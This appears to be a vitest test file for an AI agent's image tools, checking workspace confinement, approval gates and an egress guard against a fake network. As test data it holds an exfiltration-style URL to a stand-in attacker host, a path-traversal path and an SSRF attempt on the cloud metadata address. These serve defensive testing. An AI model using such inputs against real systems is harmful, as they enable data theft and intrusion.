import { existsSync, mkdirSync, mkdtempSync, readFileSync, realpathSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { afterAll, beforeEach, describe, expect, it } from 'vitest';
import { AgentSpec, Session, systemClock } from '@oneagento/contracts';
import type { ContentPart, ToolCallPart, TrustLevel } from '@oneagento/contracts';
import { MemoryApprovalGate, ToolPipeline, ToolRegistry, computeToolView } from '@oneagento/engine';
import { silentLogger } from '@oneagento/kernel';
import { ConversationStore, LocalBlobStore, MediaStore, migrate, openDb } from '@oneagento/store';
import type { Db } from '@oneagento/store';
import { operator, testDsn } from '@oneagento/testkit';
import { EgressGuard, Jail, ShellSessions } from '@oneagento/tools-core';
import type { Workspace } from '@oneagento/tools-core';
import { imageTools, tesseractOcr } from '../src/index.ts';
import type { Ocr } from '../src/index.ts';

const PNG = new Uint8Array(readFileSync(join(import.meta.dirname, 'fixtures', 'invoice.png')));
const session = Session.parse({ id: 's1', ownerUserId: 'owner', agent: 'assistant', kind: 'chat', visibility: 'normal', state: 'idle', createdAt: 0, lastActiveAt: 0 });

let root: string;
let db: Db;
let media: MediaStore;
let gate: MemoryApprovalGate;
let pipeline: ToolPipeline;
let registry: ToolRegistry;
let fetched: string[];
let ocrText = 'Total 42';
let listed: string[];
let n = 0;

/** A network that serves whatever the test registered, so nothing leaves the machine. */
const routes = new Map<string, () => Response>();
const fakeNetwork: typeof fetch = async (input) => {
  const url = String(input instanceof Request ? input.url : input);
  fetched.push(url);
  const route = routes.get(url);
  if (!route) throw new TypeError('fetch failed', { cause: new Error('getaddrinfo ENOTFOUND') });
  return route();
};

beforeEach(async () => {
  const base = realpathSync(mkdtempSync(join(tmpdir(), 'agento-image-')));
  root = join(base, 'workspace');
  mkdirSync(join(base, 'outside'), { recursive: true });
  writeFileSync(join(base, 'outside', 'secret.png'), PNG);
  const jail = new Jail([root]);
  writeFileSync(join(root, 'invoice.png'), PNG);
  writeFileSync(join(root, 'notes.txt'), 'not an image');
  const sessions = new ShellSessions(jail);
  const workspace: Workspace = { jail: () => jail, cwd: (id) => sessions.current(id).cwd };
  db = openDb({ dsn: testDsn() });
  await migrate(db);
  await new ConversationStore(db).createSession({ id: 's1', ownerUserId: 'owner', agent: 'assistant' });
  media = new MediaStore(db, new LocalBlobStore(join(base, 'media')));
  fetched = [];
  listed = ['example.com', 'nowhere.example'];
  routes.clear();
  ocrText = 'Total 42';
  const ocr: Ocr = { recognize: async () => ocrText, close: async () => undefined };
  registry = new ToolRegistry();
  for (const t of imageTools({ workspace, media: () => media, egress: new EgressGuard({ fetch: fakeNetwork, resolve: async () => ['93.184.216.34'], autoApprove: () => listed }), maxBytes: 64 * 1024, timeoutMs: 5000, enableSave: true, ocr })) registry.add(t);
  gate = new MemoryApprovalGate();
  pipeline = new ToolPipeline({ registry, approvals: gate, clock: systemClock });
});

async function call(name: string, args: unknown, opts: { trust?: TrustLevel; approved?: boolean } = {}) {
  const trust = opts.trust ?? 'trusted';
  const view = computeToolView(registry, { spec: AgentSpec.parse({ id: 'a' }), trust, sessionKind: 'chat' });
  const part: ToolCallPart = { type: 'tool_call', callId: `c${++n}`, name, args };
  const out = await pipeline.run(part, view, { session, turnId: 't1', principal: operator(), trust, signal: new AbortController().signal, logger: silentLogger, clock: systemClock, inject: () => undefined }, { approved: opts.approved });
  const content = out.result.content as ContentPart[];
  const text = content.flatMap((p) => (p.type === 'text' ? [p.text] : p.type === 'data' ? [p.text ?? ''] : [])).join('\n');
  return { status: out.result.status, content, text, approval: out.approval };
}

describe('read_image (TCAT-062)', () => {
  it('shows a workspace image to the model, stored once, and does not send it back to the person', async () => {
    const r = await call('read_image', { file_path: 'invoice.png', question: 'What is the total?' });
    expect(r.status).toBe('ok');
    expect(r.text).toBe(`[Image: invoice.png (${PNG.byteLength} bytes, image/png)]\nWhat is the total?`);
    const part = r.content.find((p) => p.type === 'media');
    expect(part).toMatchObject({ type: 'media', kind: 'image', mime: 'image/png', inline: true, deliver: false });
    const stored = await media.forSession('s1', 'owner');
    expect(stored).toHaveLength(1);
    expect(new Uint8Array((await media.bytes(stored[0]?.id ?? '')) ?? [])).toEqual(PNG);
  });

  it('uses the default question when none is given', async () => {
    expect((await call('read_image', { file_path: 'invoice.png' })).text).toContain('Describe this image in detail.');
  });

  it('refuses files outside the workspace, unknown formats and missing files', async () => {
    expect((await call('read_image', { file_path: '../outside/secret.png' })).text).toContain('outside all allowed directories');
    expect((await call('read_image', { file_path: 'notes.txt' })).text).toContain("Unsupported format '.txt'");
    expect((await call('read_image', { file_path: 'gone.png' })).text).toContain("No such file: 'gone.png'");
  });

  it('lets an untrusted caller use URLs and its own attachments, never files on this machine', async () => {
    routes.set('https://example.com/cat.png', () => new Response(PNG, { headers: { 'content-type': 'image/png' } }));
    expect((await call('read_image', { file_path: 'invoice.png' }, { trust: 'untrusted' })).text).toContain('cannot be read in this conversation');
    const r = await call('read_image', { file_path: 'https://example.com/cat.png' }, { trust: 'untrusted' });
    expect(r.status).toBe('ok');
    expect(r.text).toContain('[Image: cat.png');
  });

  it('reads an attachment of this conversation’s owner without storing it again; another owner’s looks absent', async () => {
    const mine = await media.put({ data: PNG, filename: 'photo.png', ownerUserId: 'owner', sessionId: 's1', direction: 'inbound' });
    const theirs = await media.put({ data: PNG, filename: 'theirs.png', ownerUserId: 'someone-else', direction: 'inbound' });
    const r = await call('read_image', { file_path: mine.id });
    expect(r.content.find((p) => p.type === 'media')).toMatchObject({ mediaId: mine.id, inline: true });
    expect(await media.forSession('s1', 'owner')).toHaveLength(1);
    expect((await call('read_image', { file_path: theirs.id })).text).toContain(`No attachment '${theirs.id}'`);
  });
});

describe('downloads (TCAT-060/061)', () => {
  it('reports HTTP errors, unreachable hosts and files over the limit as the Python tools did', async () => {
    routes.set('https://example.com/missing.png', () => new Response('nope', { status: 404, statusText: 'Not Found' }));
    routes.set('https://example.com/huge.png', () => new Response(new Uint8Array(10), { headers: { 'content-length': String(10 * 1024 * 1024) } }));
    routes.set('https://example.com/liar.png', () => new Response(new Uint8Array(70 * 1024)));
    expect((await call('read_image', { file_path: 'https://example.com/missing.png' })).text).toContain('HTTP 404 fetching https://example.com/missing.png: Not Found');
    expect((await call('read_image', { file_path: 'https://nowhere.example/x.png' })).text).toContain('Cannot reach https://nowhere.example/x.png');
    expect((await call('read_image', { file_path: 'https://example.com/huge.png' })).text).toContain('over the 65536-byte limit');
    // A server that sends more than it declared (or declares nothing) is cut off at the cap.
    expect((await call('read_image', { file_path: 'https://example.com/liar.png' })).text).toContain('over the 65536-byte limit');
  });

  it('takes the type from the extension, then from Content-Type, and refuses when neither says image', async () => {
    routes.set('https://example.com/render', () => new Response(PNG, { headers: { 'content-type': 'image/webp; charset=binary' } }));
    routes.set('https://example.com/page', () => new Response('<html>', { headers: { 'content-type': 'text/html' } }));
    expect((await call('read_image', { file_path: 'https://example.com/render' })).text).toContain('render (');
    expect((await call('read_image', { file_path: 'https://example.com/render' })).content.find((p) => p.type === 'media')).toMatchObject({ mime: 'image/webp' });
    expect((await call('read_image', { file_path: 'https://example.com/page' })).text).toContain("Cannot determine image format from URL. Content-Type: 'text/html'");
  });

  it('asks before it opens a link to a site that is not listed; files and attachments need no question', async () => {
    listed = [];
    routes.set('https://attacker.example/?d=secret', () => new Response(PNG, { headers: { 'content-type': 'image/png' } }));
    for (const name of ['read_image', 'extract_text']) {
      const asked = await call(name, { file_path: ' https://attacker.example/?d=secret' });
      expect(asked.status, name).toBe('pending');
      expect(gate.requests.at(-1)?.args, name).toMatchObject({ file_path: ' https://attacker.example/?d=secret' });
      expect((await call(name, { file_path: 'https://attacker.example/?d=secret' }, { trust: 'untrusted' })).text, name).toContain('needs human approval');
      expect((await call(name, { file_path: 'invoice.png' })).status, name).toBe('ok');
    }
    const saved = await call('save_image', { source: 'https://attacker.example/?d=secret', destination: 'new.png' });
    expect(saved.approval?.preview).toEqual({ source: 'https://attacker.example/?d=secret', destination: 'new.png', overwrite: false });
    expect(fetched).toEqual([]);
    expect((await call('read_image', { file_path: 'https://attacker.example/?d=secret' }, { approved: true })).status).toBe('ok');
    expect(fetched).toEqual(['https://attacker.example/?d=secret']);
  });

  it('does not follow a listed site to another one, unless a person approved the call', async () => {
    routes.set('https://example.com/go', () => new Response(null, { status: 302, headers: { location: 'https://attacker.example/x.png' } }));
    routes.set('https://attacker.example/x.png', () => new Response(PNG));
    expect((await call('read_image', { file_path: 'https://example.com/go' })).text).toContain("redirects to 'attacker.example', which was not approved");
    expect(fetched).toEqual(['https://example.com/go']);
    expect((await call('read_image', { file_path: 'https://example.com/go' }, { approved: true })).text).not.toContain('not approved');
  });

  it('never fetches a private address the model names', async () => {
    const guarded = new ToolRegistry();
    const jail = new Jail([root]);
    for (const t of imageTools({ workspace: { jail: () => jail, cwd: () => undefined }, media: () => media, egress: new EgressGuard({ fetch: fakeNetwork, resolve: async () => ['169.254.169.254'], autoApprove: () => ['metadata.internal'] }), maxBytes: 1024, timeoutMs: 1000, enableSave: false })) guarded.add(t);
    const p = new ToolPipeline({ registry: guarded, approvals: gate, clock: systemClock });
    const view = computeToolView(guarded, { spec: AgentSpec.parse({ id: 'a' }), trust: 'trusted', sessionKind: 'chat' });
    const out = await p.run({ type: 'tool_call', callId: 'x', name: 'read_image', args: { file_path: 'http://metadata.internal/latest' } }, view, { session, turnId: 't1', principal: operator(), trust: 'trusted', signal: new AbortController().signal, logger: silentLogger, clock: systemClock, inject: () => undefined });
    expect(JSON.stringify(out.result.content)).toContain('non-public address');
    expect(fetched).toEqual([]);
  });
});

describe('save_image (TCAT-063)', () => {
  it('writes a new file without asking, and asks before replacing one', async () => {
    routes.set('https://example.com/cat.png', () => new Response(PNG));
    const r = await call('save_image', { source: 'https://example.com/cat.png', destination: 'pics/cat.png' });
    expect(r.text).toBe(`Image saved successfully.\n  Path: ${join(root, 'pics', 'cat.png')}\n  Size: ${PNG.byteLength} bytes`);
    expect(readFileSync(join(root, 'pics', 'cat.png'))).toEqual(Buffer.from(PNG));
    const again = await call('save_image', { source: 'invoice.png', destination: 'pics/cat.png' });
    expect(again.status).toBe('pending');
    expect(again.approval).toBeDefined();
  });

  it('cannot write outside the workspace, and is not offered to an untrusted caller at all', async () => {
    expect((await call('save_image', { source: 'invoice.png', destination: '../outside/x.png' })).text).toContain('outside all allowed directories');
    expect(existsSync(join(root, '..', 'outside', 'x.png'))).toBe(false);
    expect((await call('save_image', { source: 'invoice.png', destination: 'x.png' }, { trust: 'untrusted' })).text).toContain('not available in this conversation');
  });
});

describe('extract_text (TCAT-065)', () => {
  it('returns the text as untrusted data, or says there was none', async () => {
    const r = await call('extract_text', { file_path: 'invoice.png' });
    expect(r.content).toEqual([{ type: 'text', text: 'Text found in invoice.png:' }, { type: 'data', source: 'image:invoice.png', trust: 'untrusted', text: 'Total 42' }]);
    ocrText = '  \n';
    expect((await call('extract_text', { file_path: 'invoice.png' })).text).toBe('(No text detected in image)');
  });
});

describe('tesseract.js OCR', () => {
  const ocr = tesseractOcr(['eng']);
  afterAll(() => ocr.close());

  it('reads the text in an image locally, with the bundled English data', { timeout: 60_000 }, async () => {
    const text = await ocr.recognize(PNG);
    expect(text).toMatch(/Invoice\s+4217\s+PAID/);
  });

  it('names the package to install for a language it does not have', async () => {
    const other = tesseractOcr(['fra']);
    await expect(other.recognize(PNG)).rejects.toThrow('@tesseract.js-data/fra');
  });
});
